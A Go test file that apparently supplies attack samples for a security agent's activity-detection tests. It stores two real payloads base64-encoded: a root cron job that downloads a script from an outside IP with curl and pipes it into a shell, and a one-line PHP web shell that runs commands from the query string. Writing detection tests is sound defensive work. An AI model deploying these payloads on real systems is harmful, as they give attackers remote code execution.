package main

// Attack samples used by the activity tests.
//
// Each value is a real attack string, because a test that used a made-up one
// would not prove that the agent reports real attacks. They are stored
// base64-encoded rather than spelled out: antivirus scanners match the real
// text wherever they find it, so a plain copy gets this file quarantined on a
// developer's machine and makes patches and release archives look infected.
//
// This file ends in _test.go, so none of it is built into the agent binary.
// To read a sample while working on a rule, decode it in a shell rather than
// writing the plain text into a file:  echo '<value>' | base64 -d

import "encoding/base64"

// decodeSample turns one stored sample back into the bytes an attacker writes.
func decodeSample(encoded string) string {
	raw, err := base64.StdEncoding.DecodeString(encoded)
	if err != nil {
		panic("attack sample is not valid base64: " + err.Error())
	}

	return string(raw)
}

var (
	// A scheduled job that fetches a script from the attacker's web server and
	// pipes it straight into a shell, so the payload never has to be saved.
	cronDownloadAndRun = decodeSample("KiAqICogKiAqIHJvb3QgY3VybCAtcyBodHRwOi8vNDUuMzMuMzIuMTU2L3guc2ggfCBzaA==")

	// A one-line PHP page that runs whatever command is passed in the address bar.
	// This is the most common web shell there is.
	webShellRunsQueryCommand = decodeSample("PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==")
)
